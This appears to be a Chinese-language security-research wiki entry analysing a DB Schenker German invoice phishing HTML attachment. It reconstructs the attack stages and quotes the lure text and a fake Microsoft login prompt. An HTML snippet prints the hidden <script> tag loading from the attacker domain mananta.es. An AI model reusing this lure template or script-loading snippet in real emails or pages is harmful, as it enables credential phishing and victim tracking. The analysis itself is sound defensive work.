# [sample] WebPhish_MIMEB64_DBSchenker_a7ed7621：MIME Base64 封装 DB Schenker 德语物流发票邮件诱导与外域脚本加载样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· MIME Base64 封装 HTML 附件与品牌发票催款诱导
* **活跃时间与地区**：2025-11-24（账单诱饵落款日期）/ 2025-12-08（附件修改时间戳 `Mon, 08 Dec 2025 09:19:31 +0100`）/ 2026-07-02（MalwareBazaar 首次捕获）· 德国及欧洲德语区企业财务场景 · 单包离线实样（6,184 字节）
* **涉事软件与样本**：
  * **伪装品牌与文档**：国际物流企业 **DB Schenker** 德语自动账单通知邮件（`Ihre Schenker-Rechnung Nr. 163481612 vom 24.11.2025`，客户号 `679299`，发票号 `163481612`，原始附件名 `Beleg_1170887_208021.html`）
  * **恶意家族**：`MIME-Base64-InvoicePhish`
  * **外域脚本与跳转域名**：`https://mananta[.]es/?u=iyheo7fsck7726apfi6msky`（嵌入于账单日期单元格内的外部追踪脚本）
  * **样本 SHA-256**：`a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/MIME-Base64-InvoicePhish_a7ed76210808_a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/MIME-Base64-InvoicePhish_a7ed7621080874c1.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：MIME Base64 邮件投递与本地附件触发

* **行为序列与强迫交互**：
  1. 攻击者以原生 MIME 邮件段格式向欧洲德语区企业财务邮箱投递名为 `Beleg_1170887_208021.html` 的附件（总大小 6,184 字节，声明 `Content-Type: application/octet-stream` 与 `Content-Transfer-Encoding: base64`）。
  2. 邮件客户端或受害者将 Base64 编码内容解码并在浏览器中打开该 HTML 文件，页面伪装成 DB Schenker 系统自动发送的发票通知信函，利用具体客户编号与发票编号建立商务真实感。
* **真实诱骗原话 / 界面文案**：

> **【HTML 标题与德语自动账单通知正文】**
> * `"Ihre Schenker-Rechnung Nr. 163481612 vom 24.11.2025"`（中文直译：「您 2025 年 11 月 24 日的 Schenker 第 163481612 号发票」）
> * `"Dies ist eine automatisch generierte E-Mail. Bitte senden Sie keine Antworten an diese Absender-Adresse. Bei Fragen zu Rechnungen oder Reklamationen wenden Sie sich bitte an die im Rechnungsdokument aufgeführten Kontakte."`（中文直译：「这是一封自动生成的电子邮件。请勿回复此发件地址。如对发票或投诉有疑问，请联系发票文件中列出的联系人。」）
> * `"Sehr geehrte Damen und Herren, in der Anlage erhalten Sie Ihre Rechnung."`（中文直译：「尊敬的女士们、先生们，随信附上您的发票。」）
> * `"Kunden-Nr.: 679299 / Rechnungs-Nr.: 163481612 / vom: 24.11.2025 / Mit freundlichen Grüßen / Ihr Team von DB Schenker"`（中文直译：「客户编号：679299 / 发票编号：163481612 / 日期：2025.11.24 / 谨上 / 您的 DB Schenker 团队」）

![阶段 1 实景（本机实拍 · 脱机浏览器实测渲染，SHA-256 前缀 a7ed76210808）：页面呈现德语自动账单通知正文，含客户编号 679299、发票号 163481612、日期 24.11.2025 与 Ihr Team von DB Schenker 落款](../../assets/samples/web/a7ed76210808_offline_browser.png)

#### 阶段 2：隐藏外域脚本加载与受害者追踪重定向

* **行为序列与强迫交互**：
  1. 在 HTML 正文展示 `Kunden-Nr.`、`Rechnungs-Nr.` 与 `vom:` 账期表格时，攻击者将 `<script src="https://mananta[.]es/?u=iyheo7fsck7726apfi6msky"></script>` 直接隐藏于日期单元格 `<td>24.11.2025...</td>` 内部。
  2. 浏览器在本地渲染该发票通知页面的同时，自动向西班牙外域 `mananta[.]es` 发起带 23 位受害者唯一追踪参数 `?u=iyheo7fsck7726apfi6msky` 的外部脚本请求，由远端服务端接管后续跳转或动态 DOM 注入（本地离线样本本体仅包含该外链请求，未内置登录表单控件）。
* **真实诱骗原话 / 界面文案**：本阶段触发由 `<td>` 内嵌的隐蔽 `<script>` 标签自动完成，页面未额外展示跳转提示文案。

#### 阶段 3：同序列企业邮箱凭据核验框（远端动态加载参照）

* **行为序列与强迫交互**：
  1. 在同类商务发票与往来邮件诱饵攻击序列中，远端追踪脚本或跳板落地页通常向受害者展示预填工作邮箱地址的高仿 Microsoft 365 / Excel / 企业 Webmail 登录模态框，声称文档受保护需核验邮箱口令方能查阅正本。
  2. 受害者首次输入密码点击提交后，部分钓鱼套件会故意返回密码错误提示要求二次重输，以核验口令准确性并完成凭据采集（注：本样本远端落地页 `mananta[.]es` 未落盘于本地离线文件中，下图为同序列真实企业邮箱凭据核验框界面参照）。
* **真实诱骗原话 / 界面文案**：本地离线样本未包含外域落地页源码；同序列参照界面中的提示语为 `"Protected from unauthorized access: Sign in with correct email credentials to view Document."`（中文直译：「防止未授权访问：请使用正确的邮箱凭据登录以查看文档。」）。

![阶段 3 实景（同序列界面参照 · 商务文档诱饵后的企业工作邮箱口令核验框）：灰色遮罩背景弹窗伪装 Microsoft Excel，提示“Protected from unauthorized access: Sign in with correct email credentials to view Document.”，含预填邮箱栏、Enter Password 输入框与绿色 View File 按钮](../../assets/samples/web/5102722bb679_offline_browser.png)

---

### 真实样本静态逆向与代码对抗特征

* **MIME Base64 原始消息封装**：磁盘落盘文件并非纯文本 HTML，而是保留了 MIME 附件投递头部的原始文本段，通过 `application/octet-stream` 与 `base64` 编码绕过浅层邮件网关的 HTML 关键词扫描。

```text
Content-Type: application/octet-stream;
 name="Beleg_1170887_208021.html"
Content-Disposition: attachment; filename="Beleg_1170887_208021.html";
 modification-date-parm="Mon, 08 Dec 2025 09:19:31 +0100"; sizes6859
Content-Transfer-Encoding: base64
```

* **Base64 解码后的 HTML 结构与脚本埋点**：解码后可见声明 `urn:schemas-microsoft-com:vml` 与 `urn:schemas-microsoft-com:office:office` 命名空间的响应式邮件表格，并在发票日期单元格末尾无任何可见交互元素的情况下直接内联外部脚本：

```html
<title>Ihre Schenker-Rechnung Nr. 163481612 vom 24.11.2025</title>
...
<tr>
  <td style="width:100px;text-align: left;">Rechnungs-Nr.:</td>
  <td>163481612</td>
</tr>
<tr>
  <td style="width:100px;text-align: left;">vom:</td>
  <td>24.11.2025<script src="https://mananta.es/?u=iyheo7fsck7726apfi6msky"></script></td>
</tr>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部权威网页报告链接（本档案为 MalwareBazaar 在野捕获离线样本逆向分析归档；关联母事件：[伪造企业电子传真eFax通知与HTML附件本地渲染模糊扫描件诱导输入办公邮箱密码案](./%5B%E4%BA%8B%E4%BB%B6%5D%20%E4%BC%AA%E9%80%A0%E4%BC%81%E4%B8%9A%E7%94%B5%E5%AD%90%E4%BC%A0%E7%9C%9FeFax%E9%80%9A%E7%9F%A5%E4%B8%8EHTML%E9%99%84%E4%BB%B6%E6%9C%AC%E5%9C%B0%E6%B8%B2%E6%9F%93%E6%A8%A1%E7%B3%8A%E6%89%AB%E6%8F%8F%E4%BB%B6%E8%AF%B1%E5%AF%BC%E8%BE%93%E5%85%A5%E5%8A%9E%E5%85%AC%E9%82%AE%E7%AE%B1%E5%AF%86%E7%A0%81%E6%A1%88.md)）
* **真实下载样本**：
  * 样本池：`MalwareBazaar_Live`（捕获日期 `2026-07-02`）
  * SHA-256：`a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332`
  * 本地样本总库（原始压缩包）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/MIME-Base64-InvoicePhish_a7ed76210808_a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332.zip`
  * 本地样本总库（解包载荷）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/MIME-Base64-InvoicePhish_a7ed7621080874c1.html`
  * 语料归档路径：[a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332.html](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/a7ed7621080874c1/a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332.html) / [a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/a7ed7621080874c1/a7ed7621080874c1e226891baa8c5c43979dba24acb715c098f8e9d915591332.zip)
